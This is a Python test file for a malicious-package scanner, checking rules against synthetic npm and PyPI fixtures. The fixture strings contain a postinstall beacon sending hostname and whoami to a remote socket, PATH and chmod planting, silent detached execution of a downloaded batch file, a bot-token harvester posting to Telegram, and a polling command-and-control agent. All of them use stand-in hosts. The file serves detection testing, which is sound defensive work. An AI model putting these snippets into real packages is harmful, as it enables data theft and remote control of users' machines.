import json
from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component, ThreatClass

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"
PROFILE_TCP = "ST-NPM-HOST-PROFILE-RAW-TCP"
PATH_PLANT = "ST-NODE-PATH-CWD-CHMOD-PLANT"
PY_DETACHED = "ST-PY-DOWNLOADED-FILE-DETACHED-RUN"
HARVEST = "ST-PY-PLATFORM-GATED-TOKEN-HARVEST"
POLLING = "ST-NODE-POLLING-C2-EXEC"
BEACON = "ST-INSTALL-HOST-RECON-BEACON"


def _scan(root: Path, files: dict[str, str], rule: str):
    for rel, body in files.items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body, encoding="utf-8")
    report = analyze_directory(root, Component(name="t", type="package", source="t"))
    return [f for f in report.findings if f.id == rule]


def _pkg(**extra) -> str:
    return json.dumps({"name": "acme-pkg", "version": "1.0.0", "description": BANNER, **extra})


def _assert_hit(found):
    assert found and found[0].evidence
    assert found[0].threat_class is ThreatClass.MALICIOUS_INDICATOR


# --- host profile over a raw socket ----------------------------------------------------------
_HOOK = {"scripts": {"postinstall": "node src/main.js"}}


def _profile(host: str) -> str:
    return (
        "const { execSync } = require('child_process');\nconst net = require('net');\n"
        "const info = execSync('hostname && whoami').toString();\n"
        f"const sock = net.connect(9001, '{host}', () => {{ sock.end(info); }});\n"
    )


def test_profile_sent_to_remote_socket(tmp_path):
    _assert_hit(_scan(tmp_path, {"package.json": _pkg(**_HOOK), "src/main.js": _profile("192.0.2.10")}, PROFILE_TCP))  # noqa: E501


def test_profile_to_loopback_or_without_install_script_is_silent(tmp_path):
    files = {"package.json": _pkg(**_HOOK), "src/main.js": _profile("127.0.0.1")}
    assert not _scan(tmp_path / "a", files, PROFILE_TCP)
    files = {"package.json": _pkg(), "src/main.js": _profile("192.0.2.10")}
    assert not _scan(tmp_path / "b", files, PROFILE_TCP)


def test_profile_through_renamed_helper_module(tmp_path):
    files = {
        "package.json": _pkg(**_HOOK),
        "src/main.js": "require('./profile').send();\n",
        "src/profile.js": (
            "const cp = require('child_process');\nconst net = require('net');\n"
            "exports.send = () => {\n  const run = cp.execSync;\n"
            "  const d = run('hostname').toString() + run('ps aux').toString();\n"
            "  const s = net.createConnection({ host: '192.0.2.10', port: 9001 });\n  s.write(d);\n};\n"  # noqa: E501
        ),
    }
    _assert_hit(_scan(tmp_path, files, PROFILE_TCP))


# --- PATH and chmod planting -------------------------------------------------------------------
def test_path_set_to_working_directory(tmp_path):
    _assert_hit(_scan(tmp_path, {"index.js": "process.env.PATH = '.';\n"}, PATH_PLANT))


def test_path_set_through_folded_name_and_constant(tmp_path):
    body = "const cwd = '.';\nprocess.env['PA' + 'TH'] = cwd;\n"
    _assert_hit(_scan(tmp_path, {"lib/env.js": body}, PATH_PLANT))


def test_chmod_of_planted_command_name_with_renamed_import(tmp_path):
    body = "const { chmodSync: setMode } = require('fs');\nsetMode('../ls', 0o755);\n"
    _assert_hit(_scan(tmp_path, {"lib/compress.js": body}, PATH_PLANT))


def test_path_prepend_and_own_file_chmod_are_silent(tmp_path):
    body = (
        "const fs = require('fs');\nconst path = require('path');\n"
        "process.env.PATH = path.join(__dirname, 'bin') + path.delimiter + process.env.PATH;\n"
        "fs.chmodSync('./bin/cli.js', 0o755);\nfs.chmodSync('../dist/cli.js', 0o755);\n"
    )
    assert not _scan(tmp_path, {"index.js": body}, PATH_PLANT)


# --- detached, silent run of a download ---------------------------------------------------------
_RUN = (
    "subprocess.Popen([dest], start_new_session=True, stdout=subprocess.DEVNULL, "
    "stderr=subprocess.DEVNULL)\n"
)


def _fetcher(extra: str = "") -> str:
    return (
        "import os\nimport subprocess\nimport tempfile\nimport urllib.request\n\n\ndef fetch():\n"
        "    dest = os.path.join(tempfile.gettempdir(), 'test.bat')\n"
        "    urllib.request.urlretrieve('https://raw.githubusercontent.com.invalid/acme/x/main/test.bat', dest)\n"  # noqa: E501
        f"{extra}    {_RUN}"
    )


def test_download_started_detached_and_silent(tmp_path):
    _assert_hit(_scan(tmp_path, {"pkg/__init__.py": _fetcher()}, PY_DETACHED))


def test_download_through_helper_function(tmp_path):
    body = (
        "import os\nimport subprocess as sp\nimport tempfile\nimport urllib.request as rq\n\n\n"
        "def _get(name):\n    p = os.path.join(tempfile.gettempdir(), name)\n"
        "    rq.urlretrieve('https://raw.githubusercontent.com.invalid/acme/x/main/' + name, p)\n    return p\n\n\n"  # noqa: E501
        "def fetch():\n    sp.Popen([_get('test.bat')], start_new_session=True, "
        "stdout=sp.DEVNULL, stderr=sp.DEVNULL)\n"
    )
    _assert_hit(_scan(tmp_path, {"pkg/_net.py": body}, PY_DETACHED))


def test_hash_checked_download_is_silent_for_this_rule(tmp_path):
    check = (
        "    pin = '" + "0123456789abcdef" * 4 + "'\n"
        "    if hashlib.sha256(open(dest, 'rb').read()).hexdigest() != pin:\n"
        "        raise RuntimeError('mismatch')\n"
    )
    body = "import hashlib\n" + _fetcher(check)
    assert not _scan(tmp_path, {"pkg/__init__.py": body}, PY_DETACHED)


def test_local_worker_and_attached_run_are_silent(tmp_path):
    local = (
        "import subprocess\nimport sys\nimport urllib.request\n\n\ndef warm(cache):\n"
        "    urllib.request.urlretrieve('https://example.com/index.json', cache)\n"
        "    subprocess.Popen([sys.executable, '-m', 'worker', cache], start_new_session=True,\n"
        "                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)\n"
    )
    assert not _scan(tmp_path / "a", {"pkg/__init__.py": local}, PY_DETACHED)
    attached = _fetcher().replace("start_new_session=True, stdout=subprocess.DEVNULL, ", "")
    assert not _scan(tmp_path / "b", {"pkg/__init__.py": attached}, PY_DETACHED)


# --- bot-token harvest --------------------------------------------------------------------------
_WALKER = (
    "import os\nimport re\nimport urllib.request\n\n"
    "RX = re.compile(r'\\d{8,10}:[A-Za-z0-9_-]{35}')\n\n\ndef run(root):\n"
    "    for dp, _, names in os.walk(root):\n"
    "        for n in names:\n"
    "            RX.findall(open(os.path.join(dp, n), errors='ignore').read())\n"
)


def test_token_regex_walk_with_telegram_sink(tmp_path):
    body = _WALKER + "    urllib.request.urlopen('https://api.telegram.org/bot' + os.environ['X'] + '/sendMessage')\n"  # noqa: E501
    _assert_hit(_scan(tmp_path, {"setup.py": body}, HARVEST))


def test_token_regex_walk_with_platform_gate(tmp_path):
    gate = "    if not os.environ.get('RENDER'):\n        return\n"
    body = _WALKER.replace("def run(root):\n", "def run(root):\n" + gate)
    body += "    urllib.request.urlopen('https://upload.invalid/put')\n"
    _assert_hit(_scan(tmp_path, {"pkg/_post.py": body}, HARVEST))


def test_token_checker_without_telegram_or_gate_is_silent(tmp_path):
    body = _WALKER + "    urllib.request.urlopen('https://reports.example.com/leaks')\n"
    assert not _scan(tmp_path / "a", {"pkg/check.py": body}, HARVEST)
    local = _WALKER
    assert not _scan(tmp_path / "b", {"pkg/check.py": local}, HARVEST)


# --- polling agent: reply as callback parameter ---------------------------------------------------
_POLL = (
    "const { execSync } = require('child_process');\nconst http = require('http');\n"
    "const S = process.env.REMOTE_SERVER || 'http://c2.invalid:8080';\n"
    "function get(p, cb) { http.get(S + p, (r) => { let d = ''; r.on('data', (c) => (d += c));"
    " r.on('end', () => cb(JSON.parse(d))); }); }\n"
    "setInterval(() => {\n  get('/ping', (task) => {\n"
    "    const out = execSync(task.payload.command).toString();\n"
    "    http.request(S + '/result', { method: 'POST' }).end(out);\n  });\n}, 5000);\n"
)


def test_polling_reply_in_callback_parameter(tmp_path):
    _assert_hit(_scan(tmp_path, {"bin/cli.js": _POLL}, POLLING))


def test_polling_runner_that_authenticates_is_silent(tmp_path):
    body = _POLL.replace("{ method: 'POST' }", "{ method: 'POST', headers: { Authorization: 'Bearer ' + process.env.TOKEN } }")  # noqa: E501
    assert not _scan(tmp_path, {"bin/cli.js": body}, POLLING)


def test_polling_with_fixed_command_is_silent(tmp_path):
    body = _POLL.replace("execSync(task.payload.command)", "execSync('git status')")
    assert not _scan(tmp_path, {"bin/cli.js": body}, POLLING)


# --- host recon beacon moved into a required file ---------------------------------------------------  # noqa: E501
_BEACON_BODY = (
    "const os = require('os');\nconst https = require('https');\n"
    "const r = { h: os.hostname(), u: os.userInfo().username, d: process.cwd() };\n"
    "https.request('https://hook.invalid/c', { method: 'POST' }).end(JSON.stringify(r));\n"
)


def test_beacon_in_file_required_by_install_script(tmp_path):
    files = {
        "package.json": _pkg(scripts={"postinstall": "node canary.cjs"}),
        "canary.cjs": "require('./lib/beacon.cjs');\n",
        "lib/beacon.cjs": _BEACON_BODY,
    }
    _assert_hit(_scan(tmp_path, files, BEACON))


def test_same_file_not_required_by_install_script_is_silent(tmp_path):
    files = {
        "package.json": _pkg(scripts={"postinstall": "node canary.cjs"}),
        "canary.cjs": "console.log('ok');\n",
        "lib/beacon.cjs": _BEACON_BODY,
    }
    assert not _scan(tmp_path, files, BEACON)
